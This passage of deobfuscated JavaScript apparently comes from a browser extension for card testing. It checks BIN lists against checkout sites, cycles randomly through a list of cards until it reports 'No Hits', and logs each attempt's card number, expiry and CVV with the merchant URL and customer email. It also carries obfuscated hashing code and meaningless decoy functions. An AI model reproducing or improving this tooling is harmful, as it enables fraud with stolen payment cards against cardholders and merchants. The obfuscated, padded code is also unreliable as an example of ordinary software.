                /* 1116352408 => large offset constant used by the obfuscated arithmetic */
                arrayInstance = new Array(
                  0x428a2f98,
                  0x71374491,
                  -0x4a3f0431,
                  -0x164a245b,
                  0x3956c25b,
                  0x59f111f1,
                  -0x6dc07d5c,
                  -0x54e3a12b,
                  -0x27f85568,
                  0x12835b01,
                  0x243185be,
                  0x550c7dc3,
                  0x72be5d74,
                  -0x7f214e02,
                  -0x6423f959,
                  -0x3e640e8c,
                  -0x1b64963f,
                  -0x1041b87a,
                  0xfc19dc6,
                  0x240ca1cc,
                  0x2de92c6f,
                  0x4a7484aa,
                  0x5cb0a9dc,
                  0x76f988da,
                  -0x67c1aeae,
                  -0x57ce3993,
                  -0x4ffcd838,
                  -0x40a68039,
                  -0x391ff40d,
                  -0x2a586eb9,
                  0x6ca6351,
                  0x14292967,
                  0x27b70a85,
                  0x2e1b2138,
                  0x4d2c6dfc,
                  0x53380d13,
                  0x650a7354,
                  0x766a0abb,
                  -0x7e3d36d2,
                  -0x6d8dd37b,
                  -0x5d40175f,
                  -0x57e599b5,
                  -0x3db47490,
                  -0x3893ae5d,
                  -0x2e6d17e7,
                  -0x2966f9dc,
                  -0xbf1ca7b,
                  0x106aa070,
                  0x19a4c116,
                  0x1e376c08,
                  0x2748774c,
                  0x34b0bcb5,
                  0x391c0cb3,
                  0x4ed8aa4a,
                  0x5b9cca4f,
                  0x682e6ff3,
                  0x748f82ee,
                  0x78a5636f,
                  -0x7b3787ec,
                  -0x7338fdf8,
                  -0x6f410006,
                  -0x5baf9315,
                  -0x41065c09,
                  -0x398e870e,
                );
                /*
                 * SUMMARY: Runs a block of module logic. Takes 2 arguments (items, arg_2_24). Returns a result.
                 */
                function callbackFnAnother(items, arg_2_24) {
                  /* 1541459225 => large offset constant used by the obfuscated arithmetic */
                  /* 528734635 => large offset constant used by the obfuscated arithmetic */
                  /* -1694144372 => numeric constant used in the surrounding arithmetic (var arrayInstanceAlt = new Array(0x6a09e667, -0x4498517b, 0x3c6ef372, -0x5ab00ac6, 0x510e5) */
                  /* 1359893119 => large offset constant used by the obfuscated arithmetic */
                  /* -1521486534 => numeric constant used in the surrounding arithmetic (var arrayInstanceAlt = new Array(0x6a09e667, -0x4498517b, 0x3c6ef372, -0x5ab00ac6, 0x510e5) */
                  /* 1013904242 => large offset constant used by the obfuscated arithmetic */
                  /* -1150833019 => numeric constant used in the surrounding arithmetic (var arrayInstanceAlt = new Array(0x6a09e667, -0x4498517b, 0x3c6ef372, -0x5ab00ac6, 0x510e5) */
                  /* 1779033703 => large offset constant used by the obfuscated arithmetic */
                  var arrayInstanceAlt = new Array(
                      0x6a09e667,
                      -0x4498517b,
                      0x3c6ef372,
                      -0x5ab00ac6,
                      0x510e527f,
                      -0x64fa9774,
                      0x1f83d9ab,
                      0x5be0cd19,
                    ),
                    arrayInstanceNext;
                  /* 64 => numeric constant used in the surrounding arithmetic (arrayInstanceNext = new Array(64);) */
                  arrayInstanceNext = new Array(64);
                  var localStateNext,
                    callArgumentOther,
                    callArgumentBackup,
                    callArgumentAgain,
                    localStateVariant,
                    callArgumentMore,
                    callArgumentLater,
                    callArgumentFurther,
                    loopCounterNext,
                    i,
                    localStateExtra,
                    localStateSecond;
                  items[arg_2_24 >> 5] |= 128 << (24 - (arg_2_24 % 32));
                  items[(((arg_2_24 + 64) >> 9) << 4) + 15] = arg_2_24;
                  for (loopCounterNext = 0; loopCounterNext < items.length; loopCounterNext += 16) {
                    localStateNext = arrayInstanceAlt[0];
                    callArgumentOther = arrayInstanceAlt[1];
                    callArgumentBackup = arrayInstanceAlt[2];
                    callArgumentAgain = arrayInstanceAlt[3];
                    localStateVariant = arrayInstanceAlt[4];
                    callArgumentMore = arrayInstanceAlt[5];
                    callArgumentLater = arrayInstanceAlt[6];
                    callArgumentFurther = arrayInstanceAlt[7];
                    for (i = 0; i < 64; i++) {
                      i < 16
                        ? (arrayInstanceNext[i] = items[i + loopCounterNext])
                        : (arrayInstanceNext[i] = helper_13(
                            helper_13(
                              helper_13(helper_12(arrayInstanceNext[i - 2]), arrayInstanceNext[i - 7]),
                              helper_11(arrayInstanceNext[i - 15]),
                            ),
                            arrayInstanceNext[i - 16],
                          ));
                      localStateExtra = helper_13(
                        helper_13(
                          helper_13(
                            helper_13(callArgumentFurther, helper_10(localStateVariant)),
                            helper_7(localStateVariant, callArgumentMore, callArgumentLater),
                          ),
                          arrayInstance[i],
                        ),
                        arrayInstanceNext[i],
                      );
                      localStateSecond = helper_13(
                        helper_9(localStateNext),
                        helper_8(localStateNext, callArgumentOther, callArgumentBackup),
                      );
                      callArgumentFurther = callArgumentLater;
                      callArgumentLater = callArgumentMore;
                      callArgumentMore = localStateVariant;
                      localStateVariant = helper_13(callArgumentAgain, localStateExtra);
                      callArgumentAgain = callArgumentBackup;
                      callArgumentBackup = callArgumentOther;
                      callArgumentOther = localStateNext;
                      localStateNext = helper_13(localStateExtra, localStateSecond);
                    }
                    arrayInstanceAlt[0] = helper_13(localStateNext, arrayInstanceAlt[0]);
                    arrayInstanceAlt[1] = helper_13(callArgumentOther, arrayInstanceAlt[1]);
                    arrayInstanceAlt[2] = helper_13(callArgumentBackup, arrayInstanceAlt[2]);
                    arrayInstanceAlt[3] = helper_13(callArgumentAgain, arrayInstanceAlt[3]);
                    arrayInstanceAlt[4] = helper_13(localStateVariant, arrayInstanceAlt[4]);
                    arrayInstanceAlt[5] = helper_13(callArgumentMore, arrayInstanceAlt[5]);
                    arrayInstanceAlt[6] = helper_13(callArgumentLater, arrayInstanceAlt[6]);
                    arrayInstanceAlt[7] = helper_13(callArgumentFurther, arrayInstanceAlt[7]);
                  }
                  return arrayInstanceAlt;
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentOther, arg_2_25). Returns computed values.
                 */
                function helper_13(callArgumentOther, arg_2_25) {
                  var joinedText = (callArgumentOther & 65535) + (arg_2_25 & 65535),
                    joinedTextAlt;
                  joinedTextAlt = (callArgumentOther >> 16) + (arg_2_25 >> 16) + (joinedText >> 16);
                  return (joinedTextAlt << 16) | (joinedText & 65535);
                }
                return {
                  hex: helper,
                  b64: helper_2,
                  any: helper_3,
                  hex_hmac: helper_14,
                  b64_hmac: helper_2,
                  any_hmac: helper_3,
                };
              })();
            console.log(moduleFacadeNext);
          }
          callback({
            ["url"]: url.url,
          });
        },
      );
      return true;
    }
  },
);
function buildHasDelete(callArgumentFifth) {
  if (mapInstance.has(callArgumentFifth)) {
    mapInstance.delete(callArgumentFifth);
  }
}
// ── function: chrome.tabs.sendMessage, chrome.tabs ──
/*
 * SUMMARY: Issues HTTP requests, then sends messages to the extension runtime and schedules delayed work and inspects browser tabs. Takes 3 arguments (callArgumentFifth, arg_2_26, callback). Returns computed values.
 */
async function sendTabMessageBusinessurl(callArgumentFifth, arg_2_26, callback) {
  if (!callback) {
    /*
     * SUMMARY: Handles asynchronous work. Returns a result.
     */
    callback = function () {
      /*
       * SUMMARY: Handles asynchronous work. Takes one argument (destructured). Returns a result.
       */
      module.exports = async (
        callbackFnBackup = () => {
          throw new Error("No redacted path provided");
        },
      ) => {
        const set = new Set(process.argv.slice(2));
        if (!set.has("--version")) {
          if (set.size !== 1) return false;
          if (!set.has("-v")) return false;
        }
        await (
          /*
           * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentOther, arg_2_27). Returns a result.
           */
          async (callArgumentOther, arg_2_27) => {
            if (callArgumentOther) return " (standalone)";
            if (arg_2_27 === (await callbackFnBackup())) return " (local)";
            return "";
          }
        )();
        return true;
      };
    };
  }
  if ("k9rirz" in helper) {
    callback();
  }
  try {
    const promise = new Promise(
        /*
         * SUMMARY: Schedules delayed work. Takes 2 arguments (callArgumentOther, callback). Returns computed values.
         */
        (callArgumentOther, callback) => {
          if ("zSizX_r" in helper) {
            callbackFnAgain();
          }
          /*
           * SUMMARY: Runs a block of module logic. Returns computed values.
           */
          function callbackFnAgain() {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (replace). Returns a result.
             */
            function callArgumentBackup(replace) {
              const optionsRecord = {};
              for (let callArgumentMore of replace.replace(/[^w]/g, "").toLowerCase())
                optionsRecord[callArgumentMore] = optionsRecord[callArgumentMore] + 1 || 1;
              return optionsRecord;
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes 2 arguments (callArgumentMore, arg_2_28). Returns a result.
             */
            function callArgumentAgain(callArgumentMore, arg_2_28) {
              const builtCharMap = buildCharMap(callArgumentMore),
                builtCharMapAlt = buildCharMap(arg_2_28);
              for (let callArgumentLater in builtCharMap)
                if (builtCharMap[callArgumentLater] !== builtCharMapAlt[callArgumentLater]) {
                  return false;
                }
              if (Object.keys(builtCharMap).length !== Object.keys(builtCharMapAlt).length) {
                return false;
              }
              return true;
            }
            function helper(callArgumentMore) {
              const builtLeftRight = buildLeftRight(callArgumentMore);
              return builtLeftRight !== 0x1 / 0x0;
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (buildLeftRight). Returns a result.
             */
            function buildLeftRight(buildLeftRight) {
              if (!buildLeftRight) {
                return -1;
              }
              const leftMap = buildLeftRight(buildLeftRight.left),
                rightMap = buildLeftRight(buildLeftRight.right),
                absMap = Math.abs(leftMap - rightMap);
              if (leftMap === 0x1 / 0x0 || rightMap === 0x1 / 0x0 || absMap > 1) {
                return 0x1 / 0x0;
              }
              const maxMap = Math.max(leftMap, rightMap) + 1;
              return maxMap;
            }
            window.__GLOBAL__HELPERS__ = {
              buildCharacterMap: callArgumentBackup,
              isAnagrams: callArgumentAgain,
              isBalanced: helper,
              getHeightBalanced: buildLeftRight,
            };
          }
          return setTimeout(() => {
            return callback(new Error("Bin check request timed out"));
          }, 5000);
        },
      ),
      fetchResult = fetch(WByKlE),
      raceMap = await Promise.race([fetchResult, promise]);
    if (!raceMap.ok) {
      console.error("[BIN CHECK] API returned error status: " + raceMap.status);
      throw new Error("API returned status " + raceMap.status);
    }
    const jsonMap = await raceMap.json();
    if (jsonMap.length > 0) {
      jsonMap.slice(0, 3).forEach((callArgumentOther, arg_2_29) => {});
      const findMap = jsonMap.find((site) => {
        return site.site && site.site.toLowerCase().includes("jenni.ai");
      });
      findMap ? 0x0 : 0x0;
    } else {
      console.warn("[BIN CHECK] API returned empty data array");
    }
    const callbackFnBackup =
        /*
         * SUMMARY: Builds regular expressions. Takes one argument (trim). Returns a result.
         */
        (trim) => {
          if (!trim) {
            return "";
          }
          let trimOutcome = trim.trim();
          const includesMap = trimOutcome.includes("://") ? trimOutcome : "https://" + trimOutcome;
          let callArgumentOther = includesMap
            .toLowerCase()
            .replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "")
            .replace(new RegExp("\\/$", ""), "")
            .split("?")[0]
            .split("#")[0]
            .trim();
          callArgumentOther = callArgumentOther.replace(new RegExp("^https?:\\/\\/(www\\.)?", ""), "");
          return callArgumentOther;
        },
      includesMap = callbackFnBackup(callArgumentFifth);
    let findMap = jsonMap.find((site) => {
      const siteMap = callbackFnBackup(site.site),
        callArgumentOther = includesMap === siteMap;
      return callArgumentOther;
    });
    if (!findMap) {
      findMap = jsonMap.find(
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (site). Returns a result.
         */
        (site) => {
          if (!site.site) {
            return false;
          }
          const siteMap = callbackFnBackup(site.site),
            includesMap = siteMap.includes(includesMap),
            includesValue = includesMap.includes(siteMap),
            callArgumentOther = includesMap.split(".").slice(-2).join("."),
            callArgumentBackup = siteMap.split(".").slice(-2).join("."),
            callArgumentAgain = callArgumentOther === callArgumentBackup,
            includesMapAlias = includesMap || includesValue || callArgumentAgain;
          return includesMapAlias;
        },
      );
    }
    findMap
      ? chrome.tabs.sendMessage(arg_2_26, {
          ["type"]: "BIN_CHECK_RESULT",
          ["found"]: true,
          ["bin"]: findMap.bin,
          ["businessUrl"]: callArgumentFifth,
        })
      : chrome.tabs.sendMessage(arg_2_26, {
          ["type"]: "BIN_CHECK_RESULT",
          ["found"]: false,
          ["businessUrl"]: callArgumentFifth,
        });
  } catch (caughtError) {
    console.error("[BIN CHECK] Error checking business URL bin:", caughtError);
    chrome.tabs.sendMessage(arg_2_26, {
      ["type"]: "BIN_CHECK_FAILED",
      ["businessUrl"]: callArgumentFifth,
      ["error"]: caughtError.message,
    });
  }
}
// ── function: chrome.tabs.query, chrome.tabs, chrome.tabs.sendMessage ──
/*
 * SUMMARY: Sends messages to the extension runtime, then produces random values and inspects browser tabs. Takes one argument (items). Returns computed values.
 */
function sendRuntimeMessageAlt(items) {
  if (!items || items.length === 0) {
    chrome.tabs.query(
      {
        ["active"]: true,
        ["currentWindow"]: true,
      },
      /*
       * SUMMARY: Sends messages to the extension runtime, then inspects browser tabs. Takes one argument (callArgumentFifth).
       */
      function (callArgumentFifth) {
        if (callArgumentFifth[0]) {
          chrome.tabs.sendMessage(callArgumentFifth[0].id, {
            ["type"]: "NO_MORE_CARDS",
          });
        }
      },
    );
    return {
      ["status"]: "error",
      ["message"]: "Card List Ended Sadly No Hits",
    };
  }
  const floorMap = Math.floor(Math.random() * items.length);
  return {
    ["status"]: "success",
    ["card"]: items[floorMap],
  };
}
// ── function: chrome.storage.local.get, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Reads and writes extension storage, then manipulates browsing history and reads the system clock. Takes 2 arguments (callArgumentFifth, buildAmountDueTimestamp).
 */
function loadFromLocalStorePaymenthistory(callArgumentFifth, buildAmountDueTimestamp) {
  chrome.storage.local.get(
    {
      ["paymentHistory"]: [],
    },
    /*
     * SUMMARY: Reads and writes extension storage, then manipulates browsing history and reads the system clock. Takes one argument (paymenthistory).
     */
    (paymenthistory) => {
      const paymenthistoryMap = paymenthistory.paymentHistory;
      let joinedText;
      typeof callArgumentFifth === "string"
        ? (joinedText = callArgumentFifth)
        : callArgumentFifth && callArgumentFifth.number
          ? (joinedText =
              "" +
              callArgumentFifth.number +
              "|" +
              callArgumentFifth.month +
              "|" +
              callArgumentFifth.year +
              "|" +
              callArgumentFifth.cvv)
          : (joinedText = "Unknown Card");
      let keywordTagVariant = "N/A";
      if (buildAmountDueTimestamp.amountDue !== null && buildAmountDueTimestamp.amountDue !== undefined) {
        if (!isNaN(buildAmountDueTimestamp.amountDue)) {
          keywordTagVariant = buildAmountDueTimestamp.amountDue;
        }
      }
      const nowMap = {
        ["timestamp"]: Date.now(),
        ["date"]: buildAmountDueTimestamp.timestamp || new Date().toISOString(),
        ["cardDetails"]: joinedText,
        ["amount"]: keywordTagVariant,
        ["currency"]: buildAmountDueTimestamp.currency || "USD",
        ["businessUrl"]: buildAmountDueTimestamp.businessUrl || "N/A",
        ["customerEmail"]: buildAmountDueTimestamp.customerEmail || "N/A",
        ["successUrl"]: buildAmountDueTimestamp.successUrl || "N/A",
      };
      paymenthistoryMap.unshift(nowMap);
      /* 50 => numeric constant used in the surrounding arithmetic (if (paymenthistoryMap.length > 50) { paymenthistoryMap.pop(); }) */
      if (paymenthistoryMap.length > 50) {
        paymenthistoryMap.pop();
      }
      chrome.storage.local.set(
        {
          ["paymentHistory"]: paymenthistoryMap,
        },
        () => {},
      );
    },
  );
}
